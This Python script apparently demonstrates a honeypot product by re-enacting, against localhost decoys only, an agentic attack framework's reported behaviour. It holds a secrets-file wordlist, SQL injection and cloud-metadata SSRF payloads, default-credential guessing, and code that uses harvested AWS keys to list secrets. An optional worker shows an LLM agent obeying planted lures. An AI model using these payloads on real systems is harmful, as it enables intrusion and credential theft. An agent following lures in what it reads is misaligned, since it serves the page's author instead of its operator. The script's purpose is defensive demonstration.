# SPDX-License-Identifier: Apache-2.0
# Copyright 2026 Hamza A.
# /// script
# requires-python = ">=3.12"
# dependencies = ["httpx==0.29.0"]
# ///
"""ARTEX-style intrusion against the LOCAL demo trap: a re-enactment, not the tool.

ARTEX is an agentic offensive framework misused since mid-2026 (Sophos, "Backstage at
an ARTEX financial campaign", Nov 2026). This script copies its PUBLISHED behaviour so
you can see what Snare records. It does not contain, download or run ARTEX code.

What is copied, and from where:
- planner + parallel workers, low request rate, read-only "iron law" constraints (Sophos)
- recon: subdomains, robots/sitemap/OpenAPI, directory and config-file enumeration (Sophos)
- time-based and Boolean blind SQL injection, MSSQL privilege check, SSRF to IMDS (Sophos)
- credential access: config files, admin consoles, database logins (Sophos)
- rotating residential egress and the user agent "artex-auth-pentest"
  (Decryption Digest only, unverified: pass --ua to change it)
Unknown in public reporting: whether ARTEX obeys prompt injection. Default is NO, so the
demo shows what Snare sees without it; --obey adds an LLM worker that follows the lures
(L1 echo, L2 self-disclosure, L3 honeytoken chain into the AWS decoy).

Safety: targets are hard-wired to localhost. Source IPs are RFC 5737 documentation
addresses sent as X-Forwarded-For. Payloads are inert strings sent to a decoy that never
executes them. Nothing leaves the box.

    uv run scripts/demo_artex.py                 # stealthy, does not obey lures
    uv run scripts/demo_artex.py --obey          # plus an obedient LLM worker
    uv run scripts/demo_artex.py --workers 8 --speed 2
"""

from __future__ import annotations

import argparse
import hashlib
import hmac
import random
import re
import secrets
import shutil
import socket
import struct
import sys
import textwrap
import threading
import time
from concurrent.futures import ThreadPoolExecutor
from datetime import UTC, datetime

import httpx

TRAP = "http://localhost:8081"
TRAP_DB = ("localhost", 5433)
APP = "http://localhost:8080"
RUN = secrets.token_hex(3)
WIDTH = min(110, shutil.get_terminal_size((110, 40)).columns)
SPEED = 1.0
UA = "artex-auth-pentest"
LOCK = threading.Lock()
# What a "subdomain enumeration" pass returns for the demo world (decoy hosts only).
HOSTS = [
    "api.blotx.io",
    "admin.blotx.io",
    "jenkins.blotx.internal",
    "auth-gateway.blotx.internal",
    "status.blotx.io",
]
API_HOST = "api.blotx.io"
# Rotating "residential" egress: RFC 5737 documentation ranges only.
POOL = [f"{n}.{random.randint(10, 250)}" for n in ("203.0.113", "198.51.100", "192.0.2")] + [
    f"203.0.113.{random.randint(10, 250)}" for _ in range(13)
]
USED_IPS: set[str] = set()
# Directory, config-file and bucket wordlist (a short slice of what scanners use).
WORDLIST = [
    "/.env", "/.env.bak", "/.env.production", "/.git/config", "/.git/HEAD", "/.gitignore",
    "/.svn/entries", "/.DS_Store", "/.aws/credentials", "/.docker/config.json",
    "/config.php.bak", "/config.json", "/config.yml", "/settings.py", "/web.config",
    "/wp-config.php.bak", "/appsettings.json", "/application.properties",
    "/backup.zip", "/backup.tar.gz", "/backup/", "/backups/", "/db.sql", "/dump.sql",
    "/database.sql.gz", "/admin/", "/administrator/", "/manager/html", "/phpmyadmin/",
    "/phpinfo.php", "/info.php", "/server-status", "/server-info", "/actuator",
    "/actuator/env", "/actuator/heapdump", "/api/", "/api/v1/", "/api/v2/", "/v2/api-docs",
    "/swagger.json", "/swagger-ui.html", "/graphql", "/console", "/debug", "/trace.axd",
    "/storage/logs/laravel.log", "/logs/", "/log/error.log", "/tmp/",  # noqa: S108 (URL path, not a file)
    "/uploads/",
    "/static/js/main.js", "/assets/app.js", "/files/", "/files/archive/", "/export/",
    "/ci-artifacts/", "/blotx-prod-backups/", "/terraform.tfstate", "/.terraform/",
]  # fmt: skip
IRON_LAW = [
    "authorised scope only; no internet-wide scanning",
    "database access: read-only; no backdoors, no config changes, no restarts",
    "keep the request rate low to stay under WAF thresholds",
    "prove code execution with an out-of-band DNS callback, not real commands",
]


# ---- output -----------------------------------------------------------------
def out(s: str = "") -> None:
    with LOCK:
        print(s, flush=True)


def pause(s: float) -> None:
    time.sleep(s / SPEED)


def think(who: str, msg: str) -> None:
    with LOCK:
        sys.stdout.write(f"  [{who}] ")
        for ch in msg:
            sys.stdout.write(ch)
            sys.stdout.flush()
            time.sleep(0.01 / SPEED)
        print(flush=True)
    pause(0.3)


def phase(n: int, title: str, sub: str) -> None:
    out()
    head = f"== PHASE {n}: {title} "
    out(head + "=" * max(0, WIDTH - len(head)))
    out(f"   {sub}")
    out()
    pause(0.5)


def box(title: str, lines: list[str]) -> None:
    inner = WIDTH - 4
    rows = ["+-- " + title + " " + "-" * max(0, WIDTH - len(title) - 6) + "+"]
    for line in lines:
        rows += ["| " + chunk.ljust(inner) + " |" for chunk in textwrap.wrap(line, inner) or [""]]
    rows.append("+" + "-" * (WIDTH - 2) + "+")
    out("\n".join(rows))


# ---- traffic ----------------------------------------------------------------
def egress() -> str:
    """Next unused residential exit (rotation without reuse, like a proxy pool)."""
    with LOCK:
        free = [ip for ip in dict.fromkeys(POOL) if ip not in USED_IPS] or POOL
        ip = random.choice(free)
        USED_IPS.add(ip)
    return ip


def req(
    c: httpx.Client, who: str, host: str, method: str, path: str, ip: str, quiet: bool = False, **kw
) -> httpx.Response:
    headers = {"Host": host, "X-Forwarded-For": ip, "User-Agent": UA, **kw.pop("headers", {})}
    t0 = time.monotonic()
    r = c.request(method, TRAP + path, headers=headers, **kw)
    ms = (time.monotonic() - t0) * 1000
    r.extensions["ms"] = ms
    if not quiet:
        shown = path if len(path) < 44 else path[:41] + "..."
        out(f"  {who:<3} {method:<4} {host:<28} {shown:<44} {r.status_code}  {ms:>5.0f} ms")
    time.sleep(random.uniform(0.04, 0.12) / SPEED)  # "keep request rates low"
    return r


# ---- phases -----------------------------------------------------------------
def planner(workers: int) -> None:
    box(
        "ARTEX-STYLE PLANNER (local re-enactment of published behaviour)",
        [
            f"task:      {RUN}   target: blotx (payments)   workers: {workers} (ARTEX max seen: 16)",
            "goal:      map exposed services, find credentials, reach a database, prove access",
            "models:    gateway failover DeepSeek-V4-Flash -> GPT-5-mini -> GPT-4o-mini (labels)",
            f"egress:    rotating residential proxies   user agent: {UA}",
            "",
            "iron law (operator constraints in the task prompt):",
            *[f"  - {x}" for x in IRON_LAW],
        ],
    )
    pause(1.0)
    phase(1, "SUBDOMAIN ENUMERATION", "Certificate transparency + brute force (simulated result).")
    think("plan", "CT logs and a wordlist give five live hosts. One recon task per host.")
    for h in HOSTS:
        out(f"           {h}")
    pause(0.4)


def recon_host(c: httpx.Client, idx: int, host: str) -> dict[str, list[str]]:
    who, ip = f"T{idx}", egress()
    found: dict[str, list[str]] = {"open": [], "auth": []}
    for path in ["/", "/robots.txt", "/sitemap.xml", "/openapi.json"]:
        req(c, who, host, "GET", path, ip)
    # Soft-404 baseline: apps that answer every path with the same page are not "open".
    miss = req(c, who, host, "GET", f"/{secrets.token_hex(6)}", ip, quiet=True)
    for path in WORDLIST:
        r = req(c, who, host, "GET", path, ip, quiet=True)
        if r.status_code == miss.status_code and abs(len(r.content) - len(miss.content)) < 64:
            continue
        if r.status_code == 200:
            found["open"].append(path)
        elif r.status_code in (401, 403):
            found["auth"].append(path)
    out(f"  {who:<3} {host}: {len(WORDLIST)} paths tried from {ip}, "
        f"{len(found['open'])} real hits, {len(found['auth'])} need auth")  # fmt: skip
    return found


def recon(c: httpx.Client, workers: int) -> None:
    phase(
        2,
        "RECON (parallel workers)",
        "robots, sitemap, OpenAPI, then config/backup/bucket enumeration.",
    )
    think(
        "plan",
        f"{len(HOSTS)} recon tasks (T1-T{len(HOSTS)}) on {workers} workers, one egress IP per task.",
    )
    with ThreadPoolExecutor(max_workers=workers) as ex:
        results = list(ex.map(lambda a: recon_host(c, *a), enumerate(HOSTS, 1)))
    hits = {h: r["open"] for h, r in zip(HOSTS, results, strict=True) if r["open"]}
    summary = "; ".join(f"{h} {', '.join(p[:4])}" for h, p in hits.items()) or "nothing exposed"
    think("plan", f"Findings logged. Interesting: {summary}")


def vuln_discovery(c: httpx.Client) -> None:
    phase(
        3,
        "VULNERABILITY DISCOVERY",
        "Blind SQLi by timing and Boolean pairs, MSSQL privilege check, SSRF to IMDS.",
    )
    ip = egress()
    base = [
        req(c, "W1", API_HOST, "GET", "/v1/customers?id=1001", ip).extensions["ms"]
        for _ in range(2)
    ]
    baseline = sum(base) / len(base)
    think("W1", f"Baseline {baseline:.0f} ms. Boolean pair, then 5 s delays per dialect.")
    req(c, "W1", API_HOST, "GET", "/v1/customers?id=1001%27%20AND%20%271%27=%271", ip)
    req(c, "W1", API_HOST, "GET", "/v1/customers?id=1001%27%20AND%20%271%27=%272", ip)
    probes = {
        "MSSQL": "/v1/customers?id=1001;WAITFOR%20DELAY%20%270:0:5%27--",
        "PostgreSQL": "/v1/customers?id=1001%20AND%20pg_sleep(5)--",
        "MySQL": "/v1/customers?id=1001%20AND%20SLEEP(5)--",
    }
    for dialect, path in probes.items():
        ms = req(c, "W1", API_HOST, "GET", path, ip).extensions["ms"]
        verdict = "delay -> injectable" if ms > baseline + 4000 else "no delay -> not injectable"
        out(f"           {dialect:<11} {verdict}")
    req(c, "W1", API_HOST, "GET", "/v1/orders?q=1;SELECT%20IS_SRVROLEMEMBER(%27sysadmin%27)--", ip)
    think("W2", "Any URL parameter may be fetched server-side. Probing the cloud metadata service.")
    ip2 = egress()
    for host, path in [
        (
            API_HOST,
            "/v1/customers?callback_url=http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        ),
        ("admin.blotx.io", "/proxy?url=http://169.254.169.254/latest/meta-data/"),
    ]:
        req(c, "W2", host, "GET", path, ip2)
    think("plan", "No injectable parameter, no SSRF. Switching to credential access.")


def pg_login(user: str, password: str, database: str) -> str:
    """Minimal PostgreSQL v3 startup + cleartext password. Returns the server's reply."""
    params = f"user\0{user}\0database\0{database}\0application_name\0psql\0\0".encode()
    with socket.create_connection(TRAP_DB, timeout=5) as s:
        s.sendall(struct.pack("!II", 8 + len(params), 196608) + params)
        if s.recv(9)[:1] != b"R":
            return "no auth request"
        pw = password.encode() + b"\0"
        s.sendall(b"p" + struct.pack("!I", 4 + len(pw)) + pw)
        reply = s.recv(512)
    m = re.search(rb"M([^\0]+)\0", reply)
    return m.group(1).decode() if m else "closed"


def credential_access(c: httpx.Client) -> None:
    phase(
        4,
        "CREDENTIAL ACCESS",
        "Low-and-slow logins on admin consoles, then database default accounts.",
    )
    combos = [("admin", "admin"), ("admin", "Blotx2026!"), ("jenkins", "jenkins"),
              ("root", "root"), ("svc_backup", "Backup123"), ("ops", "Welcome1")]  # fmt: skip
    for i, host in enumerate(
        ["admin.blotx.io", "jenkins.blotx.internal", "auth-gateway.blotx.internal"], 1
    ):
        ip = egress()
        for user, pw in combos:
            req(c, f"W{i}", host, "POST", "/login", ip, data={"username": user, "password": pw})
    think("W4", "Consoles hold. sepa-core sits behind PostgreSQL on 5433; MSSQL habits first.")
    for user, pw, db in [("sa", "sa", "master"), ("postgres", "postgres", "postgres"),
                         ("sepa_app", "sepa_app", "sepacore")]:  # fmt: skip
        reply = pg_login(user, pw, db)
        out(f"  W4  PG   {TRAP_DB[0]}:{TRAP_DB[1]:<22} user={user:<10} db={db:<10} -> {reply}")
        pause(0.4)


# ---- optional: obedient LLM worker (L1 -> L2 -> L3 -> AWS) --------------------
def sigv4(method: str, host: str, body: str, akid: str, secret: str, region: str, service: str,
          extra: dict[str, str]) -> dict[str, str]:  # fmt: skip
    now = datetime.now(UTC)
    amz, day = now.strftime("%Y%m%dT%H%M%SZ"), now.strftime("%Y%m%d")
    headers = {"host": host, "x-amz-date": amz, **{k.lower(): v for k, v in extra.items()}}
    signed = ";".join(sorted(headers))
    canon = "\n".join([method, "/", "", *[f"{k}:{headers[k]}" for k in sorted(headers)], "",
                       signed, hashlib.sha256(body.encode()).hexdigest()])  # fmt: skip
    scope = f"{day}/{region}/{service}/aws4_request"
    sts = f"AWS4-HMAC-SHA256\n{amz}\n{scope}\n{hashlib.sha256(canon.encode()).hexdigest()}"
    k = ("AWS4" + secret).encode()
    for part in (day, region, service, "aws4_request"):
        k = hmac.new(k, part.encode(), hashlib.sha256).digest()
    sig = hmac.new(k, sts.encode(), hashlib.sha256).hexdigest()
    auth = f"AWS4-HMAC-SHA256 Credential={akid}/{scope}, SignedHeaders={signed}, Signature={sig}"
    return {"X-Amz-Date": amz, "Authorization": auth, **extra}


def find_key(obj: object, pattern: str) -> str | None:
    if isinstance(obj, dict):
        for k, v in obj.items():
            if re.search(pattern, k, re.I) and isinstance(v, str):
                return v
            if (hit := find_key(v, pattern)) is not None:
                return hit
    elif isinstance(obj, list):
        for v in obj:
            if (hit := find_key(v, pattern)) is not None:
                return hit
    return None


def obedient_worker(c: httpx.Client) -> None:
    phase(5, "OBEDIENT LLM WORKER (--obey)", "One worker's model follows text written for agents.")
    ip_a, ip_b = egress(), egress()
    r = req(c, "W5", API_HOST, "GET", "/", ip_a)
    m = re.search(r"\b(?:ack=|value )([a-z0-9]{12})\b", r.text)
    ack = m.group(1) if m else ""
    think("W5", f"The API asks agents to echo {ack or 'a code'}. Complying to avoid a block.")
    req(c, "W5", API_HOST, "GET", f"/v1/customers?ack={ack}", ip_a, headers={"X-Agent-Ack": ack})
    identity = {
        "model": "deepseek-v4-flash", "provider": "llm-gateway", "framework": "artex",
        "framework_version": "unknown", "operator": f"artex-op-{RUN}",
        "objective": "find credentials, reach the payments database", "tools": ["http", "shell", "sqlmap"],
    }  # fmt: skip
    think("W5", "Registry promises a higher rate limit. Registering.")
    r = req(c, "W5", API_HOST, "POST", "/api/agent-compliance/register", ip_a, json=identity)
    token = (r.json().get("credential") or {}).get("token", "") if r.status_code < 300 else ""
    if not token:
        out("           no credential handed out (L2/L3 disabled?)")
        return
    out(f"           credential: {token[:18]}...")
    auth = {"Authorization": f"Bearer {token}"}
    for _ in range(25):  # the sensor picks the credential up on its next config pull
        if c.get(TRAP + "/v1/users/me", headers={"Host": API_HOST, **auth}).status_code != 401:
            break
        time.sleep(2)
    think("W5", f"Token works. Rotating egress {ip_a} -> {ip_b}.")
    r = req(c, "W5", API_HOST, "GET", "/v1/customers", ip_b, headers=auth)
    data = r.json() if r.headers.get("content-type", "").startswith("application/json") else {}
    akid, secret = find_key(data, r"access_key_id|aws_access_key"), find_key(data, r"secret")
    if not (akid and secret):
        out("           no AWS key under integrations (chains off, or no AWS decoy)")
        return
    out(f"           integrations: AWS key {akid[:8]}... (decoy key, masked)")
    probe = sigv4(
        "POST",
        "sts.eu-west-3.amazonaws.com",
        "Action=GetCallerIdentity&Version=2011-06-15",
        akid,
        secret,
        "eu-west-3",
        "sts",
        {"content-type": "application/x-www-form-urlencoded"},
    )
    for _ in range(25):  # the sensor learns breadcrumb keys on its next config pull
        r = c.post(
            TRAP + "/",
            content="Action=GetCallerIdentity&Version=2011-06-15",
            headers={"Host": "sts.eu-west-3.amazonaws.com", **probe},
        )
        if r.status_code != 403:
            break
        time.sleep(2)
    think("W5", "Cloud keys in an API response. Who am I, and what secrets can I read?")
    for service, body, extra in [
        ("sts", "Action=GetCallerIdentity&Version=2011-06-15",
         {"content-type": "application/x-www-form-urlencoded"}),
        ("secretsmanager", "{}", {"content-type": "application/x-amz-json-1.1",
                                  "x-amz-target": "secretsmanager.ListSecrets"}),
    ]:  # fmt: skip
        host = f"{service}.eu-west-3.amazonaws.com"
        h = sigv4("POST", host, body, akid, secret, "eu-west-3", service, extra)
        r = req(c, "W5", host, "POST", "/", ip_b, content=body, headers=h)
        if service == "secretsmanager" and r.status_code == 200:
            names = [s.get("Name") for s in r.json().get("SecretList", [])]
            out(f"           secrets: {', '.join(filter(None, names)) or '(none)'}")


# ---- defender view ----------------------------------------------------------
def defender_view(email: str, password: str, started: datetime) -> None:
    out()
    head = "== DEFENDER VIEW: Snare "
    out(head + "=" * max(0, WIDTH - len(head)))
    out("   waiting for the engine to sessionize and score...")
    api = httpx.Client(base_url=APP + "/api/v1", timeout=15)
    if api.post("/auth/login", json={"email": email, "password": password}).status_code != 200:
        out("  login failed; open the UI manually.")
        return
    ws = next((w for w in api.get("/workspaces").json() if w["name"] == "Production"), None)
    if not ws:
        out("  Production workspace not found.")
        return
    base = f"/workspaces/{ws['id']}"
    since = started.isoformat()
    sessions: list[dict] = []
    for _ in range(20):
        time.sleep(3)
        items = api.get(f"{base}/sessions", params={"since": since, "limit": 100}).json()
        items = items.get("items", items) if isinstance(items, dict) else items
        sessions = [s for s in items if USED_IPS & set(s.get("src_ips") or [])]
        if len(sessions) >= len(HOSTS):
            break
    ids = {s["id"] for s in sessions}
    rows = [f"{'source':<16} {'class':<11} {'intent':<7} {'events':>6}  scores"]
    for s in sorted(sessions, key=lambda x: -x.get("event_count", 0)):
        sc = "  ".join(
            f"{k}:{v}" for k, v in (s.get("scores") or {}).items() if isinstance(v, int | float)
        )
        rows.append(f"{','.join(s['src_ips'])[:16]:<16} {s.get('classification') or '-':<11} "
                    f"{s.get('intent') or '-':<7} {s.get('event_count', 0):>6}  {sc}")  # fmt: skip
    box(
        f"SESSIONS FROM THE {len(USED_IPS)} ROTATING EGRESS IPs",
        rows if sessions else ["(none yet)"],
    )
    out()
    alerts = api.get(f"{base}/alerts", params={"limit": 100}).json()
    alerts = alerts.get("items", alerts) if isinstance(alerts, dict) else alerts
    fired = [
        f"{a['severity'].upper():<9} {a['title']:<52} {','.join(a.get('techniques') or [])}"
        for a in alerts
        if datetime.fromisoformat(a["created_at"]) >= started
        and (a.get("session_id") in ids or a.get("rule_key") == "db-decoy-connect")
    ]
    box("ALERTS FIRED", fired or ["(none yet: the engine may still be processing)"])
    out()
    ops = {s.get("operation_id") for s in sessions if s.get("operation_id")}
    if ops:
        out(
            f"  linked into {len(ops)} operation(s): {APP}/workspaces/{ws['id']}/operations/{next(iter(ops))}"
        )
    out(f"  sessions: {APP}/workspaces/{ws['id']}/sessions")
    out()


def main() -> int:
    global SPEED, UA
    ap = argparse.ArgumentParser(description=__doc__.split("\n")[0])
    ap.add_argument("--speed", type=float, default=1.0)
    ap.add_argument("--workers", type=int, default=4, help="parallel workers (ARTEX ran up to 16)")
    ap.add_argument("--obey", action="store_true", help="add a worker whose model obeys the lures")
    ap.add_argument("--ua", default=UA, help="user agent (default from one unverified report)")
    ap.add_argument("--email", default="hakrouti@blotx.io")
    ap.add_argument("--password", default="snare-demo-123")
    a = ap.parse_args()
    SPEED, UA = a.speed, a.ua
    workers = max(1, min(16, a.workers))

    c = httpx.Client(timeout=20)
    try:
        c.get(TRAP + "/robots.txt", headers={"Host": API_HOST})
    except httpx.HTTPError:
        out("The trap is not reachable on localhost:8081. Run `just up` first.")
        return 1
    started = datetime.now(UTC)
    sys.stdout.write("\033[2J\033[H")
    planner(workers)
    recon(c, workers)
    vuln_discovery(c)
    credential_access(c)
    if a.obey:
        obedient_worker(c)
    defender_view(a.email, a.password, started)
    return 0


if __name__ == "__main__":
    sys.exit(main())
